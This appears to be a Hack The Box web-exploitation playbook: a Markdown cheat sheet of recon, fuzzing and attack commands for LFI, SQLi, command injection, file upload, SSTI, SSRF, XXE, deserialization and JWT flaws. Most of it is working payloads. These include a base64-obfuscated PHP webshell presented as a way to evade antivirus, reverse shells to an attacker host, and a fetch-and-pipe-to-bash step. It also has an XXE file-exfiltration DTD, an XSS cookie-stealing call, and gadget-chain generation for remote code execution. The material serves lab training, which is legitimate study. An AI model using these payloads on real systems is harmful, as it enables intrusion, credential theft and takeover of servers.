# 02 — Web Application Playbook

Covers web recon, content discovery, and the vulnerability classes that show up most on HTB: LFI, SQLi, command injection, file upload, SSTI, SSRF, XXE, deserialization, auth/JWT issues, and common panels/APIs.

> Save outputs under `~/htb/$MACHINE/web/`. When a payload works in Burp/curl, write the exact request in your notes.

---

## 1. Initial HTTP Recon

```bash
# Headers, redirects, cookies
curl -sI http://$TARGET
curl -skI https://$TARGET

# Save page + inspect headers/title/links/comments
curl -s http://$TARGET -o web/index.html
curl -sk https://$TARGET -o web/index-https.html
grep -iE '<title>|<!--|generator|src=|href=' web/index.html | head -n 50

# Tech fingerprint
whatweb -a 3 http://$TARGET
wafw00f http://$TARGET

# Quick Nmap web scripts
sudo nmap -Pn -p 80,443,8000,8080,8443 -sV \
  --script http-title,http-headers,http-methods,http-enum,http-git,http-robots.txt,ssl-cert $TARGET
```

Look for: server/framework versions, redirects to a hostname, custom headers, cookie flags, verbose errors, comments, JS file names, upload/download endpoints, login links.

Always test both HTTP and HTTPS and check non-standard ports (8000, 8001, 8080, 8443, 8888, 5000, 3000, 9090).

---

## 2. Hostname & VHost Discovery

If the site redirects to a hostname or mentions a domain, add it to `/etc/hosts` and browse by name first.

```bash
curl -sI http://$TARGET | grep -iE '^(HTTP|location)'
grep -RhoE '[a-zA-Z0-9._-]+\.(htb|local|com|net)' web/index.html | sort -u
```

Get a baseline response for a non-existent host:

```bash
curl -s -H "Host: nope.$DOMAIN" http://$TARGET | wc -c
```

Fuzz vhosts with ffuf:

```bash
ffuf -u http://$TARGET -H "Host: FUZZ.$DOMAIN" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs <BASELINE_SIZE> -ac -c -o web/vhosts.json -of json
```

- Use `-fs` with the baseline size, or let `-ac` auto-calibrate noisy responses.
- For HTTPS add `-k` and `https://`.
- Add every hit to `/etc/hosts` and browse it:
  ```bash
  echo "$TARGET dev.$DOMAIN" | sudo tee -a /etc/hosts
  curl -s http://dev.$DOMAIN/
  ```
- Larger lists if needed: `subdomains-top1million-20000.txt`, `bitquark-subdomains-top100000.txt`.
- Fuzz nested names too: `FUZZ.dev.$DOMAIN`.

### DNS-based discovery (when port 53 is open)

```bash
dig axfr @$TARGET $DOMAIN
gobuster dns -d $DOMAIN -r $TARGET:53 \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
dnsrecon -d $DOMAIN -n $TARGET -t std,axfr,brt \
  -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

---

## 3. Content Discovery & Fuzzing

### Directory fuzzing

```bash
ffuf -u http://$TARGET/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -mc 200,204,301,302,307,401,403 -ac -c -o web/dirs.json -of json
```

### Files & extensions

```bash
ffuf -u http://$TARGET/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt \
  -e .php,.html,.txt,.js,.json,.bak,.old,.zip,.tar.gz,.sql,.conf,.env \
  -mc 200,204,301,302,307,401,403 -ac -c -o web/files.json -of json
```

### Feroxbuster (recursive + fast)

```bash
feroxbuster -u http://$TARGET \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x php,html,txt,bak,zip -d 2 -o web/ferox.txt
```

### Gobuster

```bash
gobuster dir -u http://$TARGET \
  -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -x php,html,txt -t 40 -o web/gobuster.txt
```

### Quick sensitive-file check

```bash
for p in robots.txt sitemap.xml .git/HEAD .env .env.bak .DS_Store \
         backup.zip backup.tar.gz site.zip www.zip config.php.bak index.php.bak \
         web.config package.json composer.json swagger.json openapi.json \
         api-docs server-status phpinfo.php .htaccess; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "http://$TARGET/$p")
  [ "$code" != "404" ] && echo "$code /$p"
done
```

### Fuzzing tips

- **Always filter noise** (`-fs`, `-fw`, `-fl`, `-fc`) or you will drown in false positives.
- Include authentication when you have it:
  ```bash
  ffuf -u http://$TARGET/admin/FUZZ -b "PHPSESSID=abc123" -H "Authorization: Bearer <token>" \
    -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -ac -c
  ```
- Fuzz parameters, not just paths:
  ```bash
  ffuf -u "http://$TARGET/index.php?FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <BASE> -ac
  ```
- Fuzz HTTP methods on found endpoints: `curl -s -i -X OPTIONS http://$TARGET/api`.
- Try different wordlists: `quickhits.txt`, `common.txt`, `raft-small-words.txt`, `directory-list-2.3-medium.txt`.
- Tune threads (`-t 20`–`-t 50`) if the server struggles.
- Use `-r` to follow redirects and always recurse into discovered directories.

---

## 4. Source Review & Information Leaks

### HTML / JS review

```bash
# Collect linked files
curl -s http://$TARGET/ | grep -oE '(src|href)="[^"]+"' | sort -u

# Download JS and look for API routes / secrets
curl -s http://$TARGET/static/app.js -o web/app.js
grep -Eo '/api/[A-Za-z0-9_/?=&.-]+' web/app.js | sort -u
grep -iE 'password|secret|token|api[_-]?key|admin|debug' web/app.js | head -n 50

# Source maps
curl -s -o web/app.js.map -w '%{http_code}\n' http://$TARGET/static/app.js.map
```

Check HTML comments too: `curl -s http://$TARGET/ | grep -E '<!--'`.

### Exposed .git repository

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://$TARGET/.git/HEAD
git-dumper http://$TARGET/.git web/git-dump
cd web/git-dump
git log --oneline --all --graph
git status
git grep -iE 'pass|secret|token|api' $(git rev-list --all) | head -n 50
```

### Backups, source archives, configs

Look for `backup.zip`, `www.zip`, `site.tar.gz`, `index.php.bak`, `index.php~`, `.swp`, `.env`, `config.php`, `docker-compose.yml`, `Dockerfile`, `.sql` dumps. Download and inspect:

```bash
unzip -l backup.zip
tar -tzf site.tar.gz
cat .env
exiftool image.jpg
strings file | grep -iE 'pass|flag|secret'
```

### CMS quick wins

```bash
# WordPress
curl -s http://$TARGET/wp-json/wp/v2/users
curl -s http://$TARGET/?rest_route=/wp/v2/users
wpscan --url http://$TARGET --enumerate vp,vt,u --plugins-detection mixed -o web/wpscan.txt

# Drupal / Joomla / others
droopescan scan drupal -u http://$TARGET
joomscan -u http://$TARGET
```

### API discovery

Common paths: `/api`, `/api/v1`, `/api/v2`, `/swagger`, `/swagger-ui.html`, `/swagger-ui/`, `/openapi.json`, `/api-docs`, `/v2/api-docs`, `/graphql`, `/graphiql`, `/redoc`, `/.well-known/`, `/actuator`.

```bash
for p in api api/v1 api/v2 swagger swagger-ui.html swagger-ui openapi.json api-docs v2/api-docs graphql graphiql redoc .well-known/security.txt actuator; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "http://$TARGET/$p")
  echo "$code /$p"
done
```

---

## 5. Vulnerability Testing

### 5.1 Authentication, Default Creds & JWT

Test default credentials first (see [01 §4](01-enumeration.md)). Also try SQLi auth-bypass payloads in login forms:

```
admin' --
admin' -- -
' OR 1=1-- -
' OR '1'='1'-- -
admin'#
```

**Username enumeration:** compare error messages, response times, and forgot-password behavior. Build `web/users.txt`.

**Brute force with ffuf (single known username):**

```bash
# Baseline for a failed login
curl -s -X POST -d "username=admin&password=wrongpass" http://$TARGET/login.php | wc -c

ffuf -u http://$TARGET/login.php -X POST \
  -d "username=admin&password=FUZZ" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -w /usr/share/wordlists/rockyou.txt -mc 200 -fs <INVALID_SIZE> -t 30
```

**Brute force with Hydra (failure string):**

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET http-post-form \
  "/login.php:username=^USER^&password=^PASS^:F=Invalid username or password" -f -t 20
```

**JWT attacks** — decode/print token:

```bash
cut -d. -f1-3 token.txt | tr '.' '\n' | while read -r p; do
  python3 -c 'import base64,sys; s=sys.argv[1]; print(base64.urlsafe_b64decode(s+"="*(-len(s)%4)).decode(errors="replace"))' "$p"
done
```

- Tamper claims (`"role":"admin"`, `"user":"admin"`), re-encode (base64url, no padding) and resend.
- Try `alg: none` (strip signature).
- Crack weak HMAC secrets:
  ```bash
  hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
  # jwt_tool: https://github.com/ticarpi/jwt_tool
  python3 jwt_tool.py "$TOKEN" -T
  python3 jwt_tool.py "$TOKEN" -C -d /usr/share/wordlists/rockyou.txt
  ```
- Check `kid` path traversal / SQLi and RS256→HS256 key confusion when a public key is exposed.

**Cookie tampering:** base64-decode cookies, inspect for serialized objects or role flags, modify and resend.

Use **Burp Suite** for intercepting/replaying requests (Repeater/Intruder) — but record reproducible `curl` commands in notes.

---

### 5.2 LFI / RFI / Path Traversal

**Signals:** `?page=`, `?file=`, `?path=`, `?include=`, `?template=`, `?lang=`, download endpoints, image viewers.

**Basic tests:**

```bash
curl -s "http://$TARGET/index.php?page=../../../../../../etc/passwd"
curl -s "http://$TARGET/index.php?page=....//....//....//....//etc/passwd"
curl -s "http://$TARGET/index.php?page=..%2f..%2f..%2f..%2fetc%2fpasswd"
curl -s "http://$TARGET/index.php?page=/etc/passwd"
```

**Read PHP source with filters:**

```bash
curl -s "http://$TARGET/index.php?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

**Fuzz with a LFI wordlist:**

```bash
ffuf -u "http://$TARGET/index.php?page=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mr "root:.*:0:0:" -ac -c
```

**Files worth reading**

| Path | Why |
|---|---|
| `/etc/passwd` | Usernames, shells, home directories |
| `/etc/hosts`, `/etc/hostname` | Internal hostnames |
| `/proc/self/environ`, `/proc/self/cmdline` | Env vars, app path, secrets |
| `/proc/net/tcp` | Listening ports (hex) |
| `/var/www/html/config.php`, `.env` | DB credentials |
| `~/.ssh/id_rsa` | SSH key |
| `/var/log/apache2/access.log`, `/var/log/nginx/access.log` | Log poisoning |
| `/var/lib/php/sessions/sess_<PHPSESSID>` | Session poisoning |
| `/var/mail/<user>`, `/var/spool/mail/<user>` | Password resets / creds |

**LFI → RCE via log poisoning:**

```bash
# Inject a PHP cmd shell into the access log via User-Agent.
# Build the payload with base64 so local AV does not quarantine the command:
UA="GIF89a$(echo 'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+' | base64 -d)"
curl -s -A "$UA" http://$TARGET/

# Include the log and execute
curl -sG "http://$TARGET/index.php" \
  --data-urlencode "page=/var/log/apache2/access.log" \
  --data-urlencode "cmd=id"
```

Use `/var/log/nginx/access.log` or `/var/log/httpd/access_log` if Apache's log is not there.

**LFI → RCE via session files:**

1. Find a page that stores user input in the session (profile name, etc.).
2. Set your value to the same PHP one-liner generated by the base64 command above (`cmd` GET parameter executed through `system()`).
3. Include `/var/lib/php/sessions/sess_<PHPSESSID>` (or `/tmp/sess_<PHPSESSID>`).

**PHP wrappers:**

- `data://text/plain,<?php ... ?>` — only if `allow_url_include=On` (encode the PHP code in base64 with `data://text/plain;base64,...`).
- `expect://id` — only if the expect extension is installed.
- `php://filter/convert.base64-decode/resource=...` with PHP filter chains (`php_filter_chain_generator`) for filter-only RCE on modern PHP.

**RFI:** only if `allow_url_include=On`. Host a PHP shell and include it:

```bash
# attacker
echo 'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+' | base64 -d > web/rfi.php
serve 8000
# target
curl "http://$TARGET/index.php?page=http://$LHOST:8000/rfi.php&cmd=id"
```

---

### 5.3 SQL Injection

**Signals:** login/search/filter inputs, numeric `?id=`, `?sort=`, cookies, SQL error messages.

**Manual detection:**

```
'
"
')
';
' --
' OR 1=1-- -
' AND 1=2-- -
' OR SLEEP(5)-- -             (MySQL)
'; WAITFOR DELAY '0:0:5'-- -  (MSSQL)
'||pg_sleep(5)--              (PostgreSQL)
```

**Determine columns and output (UNION):**

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -        -- increment until error
' UNION SELECT 1,2,3-- -
```

**DBMS fingerprinting:**

```sql
-- MySQL / MariaDB
' UNION SELECT @@version,database(),user()-- -
-- MSSQL
' UNION SELECT @@version,db_name(),system_user-- -
-- PostgreSQL
' UNION SELECT version(),current_database(),current_user-- -
-- SQLite
' UNION SELECT sqlite_version(),2,3-- -
```

**Extract schema (MySQL example):**

```sql
' UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata-- -
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users-- -
```

**sqlmap — the fast path:**

```bash
# GET parameter
sqlmap -u "http://$TARGET/product.php?id=1" --batch --dbs

# POST form
sqlmap -u "http://$TARGET/login.php" --data="username=admin&password=test" --batch --level=5 --risk=3 --dbs

# From a saved Burp request (best for headers/cookies/JSON)
sqlmap -r web/login.request --batch --dbs --threads=5

# With a cookie
sqlmap -u "http://$TARGET/account.php?id=1" --cookie="PHPSESSID=abc123" --batch --dbs
```

Useful sqlmap options:

```bash
-D appdb -T users --dump          # dump a table
-D appdb -T users --columns       # list columns
--dump-all --exclude-sysdbs       # dump everything
--sql-shell                       # interactive SQL
--os-shell                        # webshell/cmd if FILE priv + webroot known
--file-read=/etc/passwd
--file-write=web/shell.php --file-dest=/var/www/html/shell.php
--technique=BEUSTQ --dbms=mysql
--tamper=space2comment            # basic WAF bypass
--flush-session                   # discard cached results
--proxy=http://127.0.0.1:8080     # through Burp
```

Note: `--risk=3` can modify data; fine on a lab box, dangerous elsewhere. Save the raw request from Burp (right click → Save item) or build it by hand.

**NoSQL injection (MongoDB / JSON APIs):**

```bash
curl -s -X POST http://$TARGET/login \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

Also try URL-encoded forms (`username[$ne]=x&password[$ne]=x`) and `' || '1'=='1` style payloads.

**After SQLi:** dump creds → crack → reuse on SSH/SMB/WinRM; read files; write a webshell when `FILE` privilege and a writable web root exist.

---

### 5.4 Command Injection

**Signals:** ping/traceroute/DNS lookup forms, backup/export/convert features, image processing, `host=`, `ip=`, `filename=`, `cmd=`.

**Payloads (URL-encode when needed):**

```
;id
|id
|| id
&& id
& id
$(id)
`id`
%0aid
127.0.0.1;id
127.0.0.1|id
127.0.0.1%0aid
```

**Blind confirmation with time delay:**

```
; sleep 5
| sleep 5
$(sleep 5)
127.0.0.1; ping -c 5 127.0.0.1
```

**Write output to a web-accessible file:** `; id > /var/www/html/out.txt`

**Reverse shell via injection:**

```bash
# URL-encode helper
python3 -c 'import urllib.parse; print(urllib.parse.quote("bash -c \"bash -i >& /dev/tcp/'$LHOST'/4444 0>&1\""))'
```

Or make the target pull and run a script:

```bash
# attacker
printf '#!/bin/bash\nbash -i >& /dev/tcp/%s/4444 0>&1\n' "$LHOST" > web/shell.sh
serve 8000
listen 4444
# inject: ; curl -s http://LHOST:8000/shell.sh | bash
```

---

### 5.5 File Upload

**Signals:** avatars, attachments, imports, resume/image uploads.

**Map the behavior:** upload a harmless file, note the response, stored path, and direct access. Check `/uploads`, `/upload`, `/files`, `/images`, `/media`.

**Test extensions:**

```
.php .php3 .php4 .php5 .php7 .phtml .phar .pgif .inc
.jsp .jspx .war
.asp .aspx .ashx .asmx .cer
.py .pl .cgi .shtml
```

**Minimal PHP webshell** — generate it from base64 so local AV does not quarantine the command (the decoded file runs the `cmd` GET parameter through `system()`):

```bash
echo 'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+' | base64 -d > shell.php
```

**Bypass validation (use Burp or curl):**

| Defense | Bypass |
|---|---|
| Client-side JS check | Intercept with Burp or send with `curl` |
| `Content-Type` check | `curl -F 'file=@shell.php;type=image/png'` |
| Magic-byte check | Add a GIF header so it passes as an image: `(printf 'GIF89a'; echo 'PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+' | base64 -d) > shell.php` |
| Extension blacklist | `.phtml`, `.php5`, `.phar`, `.php.jpg`, `.pHp`, trailing space/dot, double extension |
| `.htaccess` upload allowed | Upload `.htaccess` with `AddType application/x-httpd-php .jpg`, then upload `shell.jpg` |
| Filename path traversal | `filename="../../../../var/www/html/shell.php"` |
| Zip extraction | Zip-slip / upload archive containing shell if auto-extracted |

Example `.htaccess`:

```apache
AddType application/x-httpd-php .jpg
```

**Execute:**

```bash
curl -s "http://$TARGET/uploads/shell.php?cmd=id"
curl -sG "http://$TARGET/uploads/shell.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1'"
```

Kali's built-in webshells: `/usr/share/webshells/` (`php/`, `jsp/`, `aspx/`, `asp/`).

---

### 5.6 SSTI (Server-Side Template Injection)

**Detection payloads:**

```
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
{{7*'7'}}
```

- `{{7*7}}` → `49` suggests Jinja2 / Twig / Nunjucks.
- `{{7*'7'}}` → `7777777` (Jinja2) vs `49` (Twig).
- `${7*7}` → `49` suggests Freemarker, Java EL, or Thymeleaf.

**Jinja2 (Flask) → RCE:**

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ url_for.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__['os'].popen('id').read() }}
```

Reverse shell via `popen`:

```jinja2
{{ cycler.__init__.__globals__.os.popen('curl http://LHOST:8000/shell.sh | bash').read() }}
```

If quotes/underscores are filtered, use `request.args`, `|attr()`, or string concatenation.

**Twig (PHP):**

```twig
{{ ['id']|filter('system') }}
{{ ['id']|map('system')|join }}
{{ ['id']|sort('system') }}
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
```

**Freemarker (Java):**

```ftl
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
```

**Ruby ERB:**

```erb
<%= system('id') %>
<%= `id` %>
```

**Node.js (Pug / EJS):**

```js
#{process.mainModule.require('child_process').execSync('id')}
```

(Newer Node: look up `global.process.mainModule.constructor._load('child_process').execSync('id')`.)

**Playbook:** detect engine → read config/env or execute commands → reverse shell or creds. `SSTImap` can automate, but manual payloads are more reliable under filtering.

---

### 5.7 SSRF (Server-Side Request Forgery)

**Signals:** image fetch by URL, webhooks, PDF generators, import-from-URL, `url=`, `dest=`, `path=`, `redirect=`.

**Confirm callback:**

```bash
# attacker
python3 -m http.server 8000
# in the app
url=http://$LHOST:8000/test
```

**Loopback and filter bypasses:**

```
http://127.0.0.1:80
http://localhost:80
http://[::1]:80
http://127.1:80
http://2130706433:80        (decimal 127.0.0.1)
http://0x7f000001:80
http://0177.0.0.1:80
http://allowed-host@127.0.0.1/
```

**Internal port scan through the SSRF** (filter by response size/status):

```bash
seq 1 10000 > web/ports.txt
ffuf -u "http://$TARGET/fetch?url=http://127.0.0.1:FUZZ" \
  -w web/ports.txt -fs <BASELINE> -ac -c -t 20
```

**What to reach internally:**

- Admin panels / internal apps (Grafana, Kibana, Jenkins)
- Redis `6379` → webshell/SSH key (gopher:// or dict:// if supported)
- Docker API `2375` → host mount RCE
- `file:///etc/passwd` if the handler allows `file://`
- Cloud metadata: `http://169.254.169.254/latest/meta-data/`

**Bypasses:** redirects on your own server, `@` userinfo trick, fragments, encoded characters, DNS rebinding, IPv6/IPv4-mapped forms.

---

### 5.8 XXE (XML External Entity)

**Signals:** XML/SOAP input, SVG upload, `Content-Type: application/xml`, import features.

**In-band file read:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

Adapt the element name to the app's XML schema. For PHP source code:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">]>
```

**Test JSON endpoints with XML:** change `Content-Type` to `application/xml` and send the equivalent XML.

**Blind / OOB exfiltration** — host `web/evil.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://LHOST:8000/?x=%file;'>">
%eval;
%exfil;
```

Send:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://LHOST:8000/evil.dtd"> %xxe;]>
```

Watch your listener (`nc -lvnp 8000` or the Python HTTP server logs). Use `php://filter/convert.base64-encode/resource=...` inside the entity if the file has newlines that break the URL.

**SVG upload variant:**

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

**RCE via `expect://`** (rare): `<!ENTITY xxe SYSTEM "expect://id">`.

---

### 5.9 Insecure Deserialization

**Signals:** cookie values starting with `rO0AB` (Java serialized, base64), `O:8:` / `a:2:` (PHP), `gASV` / `\x80\x04` (Python pickle), `AAEAAAD/////` (.NET), `ViewState`, remember-me cookies, YAML/XML object input.

**PHP — phpggc:**

```bash
git clone https://github.com/ambionics/phpggc ~/tools/phpggc
php ~/tools/phpggc/phpggc -l | grep -iE 'laravel|symfony|monolog|guzzle|wordpress'
php ~/tools/phpggc/phpggc Laravel/RCE9 system 'id'
php ~/tools/phpggc/phpggc Monolog/RCE1 system 'curl http://LHOST:8000/shell.sh|bash' -b
```

Put the generated (base64) value into the vulnerable cookie/parameter.

**Java — ysoserial:**

```bash
# URLDNS gadget for detection (callback to your listener)
java -jar ysoserial.jar URLDNS http://LHOST:8000/ | base64 -w0

# Command execution (pick gadget matching target libraries)
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0
java -jar ysoserial.jar CommonsBeanutils1 'id' | base64 -w0
```

Common gadgets: `CommonsCollections1`–`7`, `CommonsBeanutils1`, `Spring1/2`, `Groovy1`, `Hibernate1`, `JRMPClient`. Match the gadget to libraries found in error messages/classpath.

**Python pickle:**

```python
python3 - <<'EOF'
import pickle, os, base64

class R:
    def __reduce__(self):
        return (os.system, ("id",))

print(base64.b64encode(pickle.dumps(R())).decode())
EOF
```

Use `curl http://LHOST:8000/x` or a reverse shell command inside `os.system`.

**.NET — ysoserial.net (run on Windows or under Wine):**

```powershell
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -c "cmd /c whoami" -o base64
ysoserial.exe -g TextFormattingRunProperties -f ObjectDataProvider --command="cmd /c powershell -c ..." -o base64
```

Look up the right formatter/gadget for the target (ViewState, Json.NET, BinaryFormatter, LosFormatter, etc.).

---

### 5.10 Other Web Checks Worth Doing

- **IDOR / Broken Access Control:** change numeric IDs, UUIDs, `user_id`, `account`, `file`, `download?file=`; check hidden fields and API responses; try `X-Forwarded-For: 127.0.0.1`, `X-Original-URL: /admin`, `X-Rewrite-URL: /admin`, path normalization tricks, HTTP method changes.
- **Forced browsing:** `/admin`, `/dashboard`, `/api/admin`, `/debug`, `/console`, `/backup`.
- **Open redirect:** `?next=`, `?redirect=`, `?url=`, `?return=`.
- **Host header injection:** set `Host: $LHOST` or `X-Forwarded-Host: $LHOST` on password-reset/registration pages; watch for a reset link hitting your listener.
- **XSS (only when relevant):** if an admin bot exists, steal cookies or make the admin act:
  ```html
  <script>fetch('http://LHOST:8000/?c='+document.cookie)</script>
  ```
- **Directory listing / `.DS_Store` leaks:**
  ```bash
  curl -s http://$TARGET/.DS_Store -o web/.DS_Store && strings web/.DS_Store
  ```
- **Exposed `server-status`:** `curl -s http://$TARGET/server-status`.
- **Source disclosure through backups/editor files:** `.php.bak`, `.php~`, `.php.swp`, `.git`, `composer.lock`, `package-lock.json`.

---

## 6. Panels, Frameworks & Quick Wins

| Target | Check | Exploit path |
|---|---|---|
| **Spring Boot Actuator** | `/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/gateway/routes` | Heapdump/env secrets; CVE-2022-22947 SpEL RCE |
| **Tomcat Manager** | `/manager/html`, `/host-manager/html` | Default creds, deploy WAR webshell ([03 §23](03-services.md)) |
| **Jenkins** | `/script`, `/manage`, `/api/json` | Unauthenticated script console → Groovy RCE |
| **phpMyAdmin / Adminer** | `/phpmyadmin`, `/adminer.php` | DB creds from config, SQL → file write |
| **Grafana** | `/login` | `admin:admin`, old plugin path traversal CVEs |
| **Kibana** | `/app/home` | Unauth dashboards / old CVEs |
| **Elasticsearch** | `:9200` | Unauth data dump |
| **Webmin** | `:10000` | Default creds, CVE-2019-15107 |
| **Apache Solr** | `:8983/solr/` | Unauth config API / Velocity RCE (old versions) |
| **WordPress** | `/wp-login.php`, `/wp-json/wp/v2/users` | Plugin CVEs, user enum, xmlrpc brute force |
| **Drupal / Joomla** | `/CHANGELOG.txt`, `/administrator` | Known CVEs via `droopescan`/`searchsploit` |
| **Swagger / OpenAPI** | `/swagger`, `/openapi.json` | Hidden endpoints, debug params, auth bypass |

**Nuclei & Nikto** (run after manual recon, filter noise):

```bash
nuclei -u http://$TARGET -severity low,medium,high,critical -o web/nuclei.txt
nuclei -u http://$TARGET -tags cve,exposure,panel,misconfig -o web/nuclei-tags.txt
nikto -h http://$TARGET -o web/nikto.txt
```

---

## 7. Web → Shell Checklist

- [ ] Found all vhosts and added them to `/etc/hosts`
- [ ] Directory/file fuzzing done with at least two wordlists + extensions
- [ ] Source / JS / `.git` / backups reviewed for secrets and routes
- [ ] Login tested for default creds, SQLi bypass, username enumeration
- [ ] Every input tested for LFI, SQLi, command injection, SSTI, SSRF, XXE
- [ ] File uploads tested for extension/content-type/magic-byte bypasses
- [ ] Credentials found anywhere tried on every other service (SSH/SMB/WinRM/DB)
- [ ] Working RCE → reverse shell upgraded to TTY (see [04](04-foothold-and-shells.md))
- [ ] Next: local privesc — [Linux](05-linux-privesc.md) / [Windows](06-windows-privesc.md)
